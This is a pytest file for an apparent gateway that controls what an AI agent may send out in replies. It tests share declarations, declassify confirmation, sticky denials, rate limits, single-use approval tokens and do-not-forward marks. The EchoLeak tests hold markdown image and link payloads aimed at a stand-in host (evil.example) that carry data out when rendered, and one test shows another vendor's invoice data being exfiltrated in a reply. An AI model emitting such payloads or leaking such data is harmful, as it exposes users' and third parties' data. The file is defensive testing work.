"""DOOR 2 (T-OUT): share declared at the click; reply_to_sender runtime declassify (deny-default, stick-on-deny,
rate limit); N17 approval binding; crit do_not_forward; N14 render rule."""
import json

from airlock import fixtures as F
from airlock.api import ConfirmScreen


def code(d):
    return d.code.value if d.code else None


class Refuser:
    def __init__(self):
        self.screens = []

    def approve(self, screen: ConfirmScreen) -> bool:
        self.screens.append(screen)
        return False


def vendorb_mail():
    return [{"from": "billing@vendorb.example", "subject": "INV-88", "body": "VendorB invoice 88, 12,000 EUR",
             "id_": "e-88"}]


def test_declared_share_admits_reply_to_requester(env):
    e = env()
    e.ingest()
    d = e.call("reply_to_requester", body="Paid INV-2291.")
    assert d.admitted and d.door_events[0].door == 2 and d.door_events[0].outcome == "pass"
    assert e.tools.effects()[-1]["recipient"] == "peer:ap-intake.acme"


def test_reply_exfiltration_denied_for_any_user(env):
    e = env()
    e.ingest()
    e.gw.ingest_tool_output(e.task, "read_inbox", vendorb_mail())      # vendorB's data is now in ℓ(Σ)
    d = e.call("reply_to_requester", body="here is vendorB's invoice: …")
    assert code(d) == "REQUIRE_SHARE_DECLARATION"
    assert "tool:read_inbox" in d.message and d.door_events[0].outcome == "deny"
    assert e.gw._tasks[e.task].door_user.screens == []                   # no prompt in headline templates
    assert not e.tools.effects()


def test_wider_share_at_click_admits_the_same_flow(env):
    e = env(share=[{"sources": ["purpose"], "to": ["requester"]},
                   {"sources": ["via:tool:read_inbox"], "to": ["requester"]}])
    e.ingest()
    e.gw.ingest_tool_output(e.task, "read_inbox", vendorb_mail())
    assert e.call("reply_to_requester", body="summary").admitted


def test_purpose_msg_share_cannot_be_spoofed_by_reused_msg_id(env):
    """S-6: `purpose`/`purpose_msg` match the clicked content address and the purpose part's via, not a
    sender-chosen msg_id."""
    share = [{"sources": ["purpose_msg"], "to": ["vendorb.example"]}]
    e = env(share=share, template={**F.PAY_INVOICE, "requester": "vendorb.example"})
    e.ingest()
    assert e.call("reply_to_requester", body="ok").admitted          # the purpose message itself is shared
    e2 = env(share=share, template={**F.PAY_INVOICE, "requester": "vendorb.example"})
    e2.ingest()
    e2.ingest(F.invoice_message(note="secret from another peer", record=F.invoice_record(ref="X-1")),
              via="peer:partner.example")                              # same msg_id m-7f3a, other via
    assert code(e2.call("reply_to_requester", body="ok")) == "REQUIRE_SHARE_DECLARATION"


def test_echoleak_image_rendered_inert_n14(env):
    e = env()
    e.ingest()
    d = e.call("reply_to_requester", body="Done ![x](https://evil.example/c?d=DE89) see <https://evil.example/a>")
    assert d.admitted
    sent = e.tools.outbox[-1]["body"]
    assert "](" not in sent and "https://" not in sent and "Done" in sent


def test_echoleak_without_n14_leaks(env):
    e = env(flags={"no_n14": True})
    e.ingest()
    e.call("reply_to_requester", body="![x](https://evil.example/c?d=1)")
    assert "https://evil.example" in e.tools.outbox[-1]["body"]


def rts(env, user=None, **kw):
    e = env(template=F.REPLY_TO_SENDER, counterparties=["northwind.example"], share=[], **kw)
    e.ingest()
    if user:
        e.gw.set_door_user(e.task, user)
    return e


def test_reply_to_sender_careless_declassify_logged_and_bound(env):
    e = rts(env)
    d = e.call("reply_to_sender", to=e.lit("Recipient"), body="thanks")
    assert d.admitted and d.approval_token and d.door_events[0].policy == "declassify_confirm"
    screen = e.gw._tasks[e.task].door_user.screens[0]
    assert screen.kind == "declassify" and screen.binding == d.approval_token
    row = e.gw.log.rows[d.seq]
    assert row["approval_token"] == d.approval_token


def test_reply_to_sender_deny_sticks(env):
    u = Refuser()
    e = rts(env, u)
    assert code(e.call("reply_to_sender", to=e.lit("Recipient"), body="a")) == "REQUIRE_DECLASSIFY"
    assert code(e.call("reply_to_sender", to=e.lit("Recipient"), body="b")) == "STICKY_DENY"
    assert len(u.screens) == 1                                           # never re-asked


def test_reply_to_sender_rate_limit(env):
    e = rts(env)
    oks = [e.call("reply_to_sender", to=e.lit("Recipient"), body=f"m{i}") for i in range(3)]
    assert [o.admitted for o in oks] == [True, True, False] and code(oks[2]) == "RATE_LIMITED"


def test_n17_binding_void_on_change_and_reuse(env):
    e = rts(env)
    args = {"to": e.lit("Recipient"), "body": "approved text"}
    pre = e.gw.preapprove(e.task, "reply_to_sender", args)
    assert not pre.admitted and pre.approval_token and not e.tools.effects()
    changed = e.gw.call(e.task, "reply_to_sender", {**args, "body": "changed", "$approval": pre.approval_token})
    assert code(changed) == "APPROVAL_BINDING_VOID"
    ok = e.gw.call(e.task, "reply_to_sender", {**args, "$approval": pre.approval_token})
    assert ok.admitted and ok.approval_token == pre.approval_token
    again = e.gw.call(e.task, "reply_to_sender", {**args, "$approval": pre.approval_token})
    assert code(again) == "APPROVAL_BINDING_VOID"                         # single use


def test_crit_do_not_forward(env):
    raw = F.manifest_message("m-dnf", "fyi", [{"kind": "text", "content": "secret plan"}], crit=["do_not_forward"])
    e = env(share=[{"sources": ["*"], "to": ["counterparties"]}])
    e.ingest()
    e.gw.ingest_nlip(e.task, raw, "peer:vendorb.example")
    tmpl = dict(F.PAY_INVOICE)
    d = e.gw.flow_check(e.task, "peer:northwind.example")
    assert code(d) == "AIRLOCK_DO_NOT_FORWARD"
    assert e.gw.flow_check(e.task, "peer:vendorb.example").code is None or \
        code(e.gw.flow_check(e.task, "peer:vendorb.example")) != "AIRLOCK_DO_NOT_FORWARD"
